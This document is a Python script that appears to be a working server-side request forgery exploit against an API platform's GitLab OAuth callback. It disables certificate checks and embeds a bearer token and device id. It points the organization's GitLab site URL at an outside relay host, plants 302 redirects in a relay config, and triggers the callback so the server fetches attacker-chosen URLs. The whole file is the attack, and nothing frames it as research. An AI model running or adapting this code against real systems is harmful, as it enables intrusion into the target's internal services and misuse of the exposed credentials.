import json,ssl,urllib.request,urllib.error,urllib.parse,time,random,re,sys,html,os
BASE='https://api.eu.apidog.com'
CFG='/root/relay90665.json'
RELAY='https://clash.tg-cc755.cn:8451'
CTX=ssl.create_default_context(); CTX.check_hostname=False; CTX.verify_mode=ssl.CERT_NONE
OP=urllib.request.build_opener(urllib.request.ProxyHandler({}),urllib.request.HTTPSHandler(context=CTX))
TOK='Bearer X-0SW01Zx1tgmJfHHjhsOr8fXbV1NmKo'; DEV='8213590c881627c48fbad494e5fa8d03'
UID=353057; OID=345686; TEAM=19777
PREFIX='i90733_'

def req(path,method='GET',body=None,timeout=40,hdr=None):
    h={"Accept":"application/json","User-Agent":"Mozilla/5.0","X-Device-Id":DEV,"Origin":"https://app.eu.apidog.com","Referer":"https://app.eu.apidog.com/","X-Client-Mode":"WEB","X-Client-Version":"2.8.57","Accept-Language":"en-US","Authorization":TOK}
    if hdr:
        for k,v in hdr.items(): h[k]=v
    data=None
    if body is not None: data=json.dumps(body).encode(); h["Content-Type"]="application/json"
    r=urllib.request.Request(BASE+path,data=data,headers=h,method=method)
    try:
        with OP.open(r,timeout=timeout) as x: return x.status,x.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e: return e.code,e.read().decode('utf-8','replace')
    except Exception as e: return -1,repr(e)

def set_siteurl(url):
    s,b=req('/api/v1/organizations/%d/gitlab-setting'%OID,'PUT',body={"siteUrl":url,"clientId":"testcid","clientSecret":"testsec"})
    return s,b[:200]

def add_code(key,location):
    d=json.load(open(CFG)); d.setdefault('codes',{})[key]={"status":302,"location":location}
    tmp=CFG+'.tmp90733'; json.dump(d,open(tmp,'w')); os.replace(tmp,CFG)

def trigger(key,timeout=25):
    nonce=str(int(time.time()*1000))+str(random.randint(0,9999))
    state="0_gitlab_%d_0_organization_%d_%s_AutoImport"%(UID,TEAM,nonce)
    path="/api/v1/projects/git-connections/gitlab-callback?"+urllib.parse.urlencode({"code":key,"state":state})
    h={"Accept":"text/html","User-Agent":"Mozilla/5.0","X-Device-Id":DEV,"Origin":"https://app.eu.apidog.com","Referer":"https://app.eu.apidog.com/","X-Client-Version":"2.8.57","Authorization":TOK}
    r=urllib.request.Request(BASE+path,headers=h,method="GET")
    t=time.time()
    try:
        with OP.open(r,timeout=timeout) as x: s=x.status; b=x.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e: s=e.code; b=e.read().decode('utf-8','replace')
    except Exception as e: s=-1; b=repr(e)
    dt=round(time.time()-t,1); bt=html.unescape(b)
    m=re.search(r'[?&]error=([^&#"\s]*)',bt)
    err=urllib.parse.unquote(m.group(1)) if m else None
    return {"http":s,"dt":dt,"error":err,"raw":(None if err is not None else bt[:1500])}

def ssrf(target_url,timeout=25,label=None):
    key=PREFIX+(label or str(int(time.time()*1000)%100000))+'_'+str(random.randint(0,9999))
    # absorb appended /oauth/token onto query: end target with '?'
    loc=target_url if target_url.endswith('?') else target_url+'?'
    add_code(key,loc)
    return trigger(key,timeout)

if __name__=="__main__":
    print("SET", set_siteurl(RELAY), flush=True)
    args=sys.argv[1:]
    for t in args:
        r=ssrf(t)
        print(json.dumps({"t":t,"r":r})[:1800], flush=True)
        time.sleep(0.3)
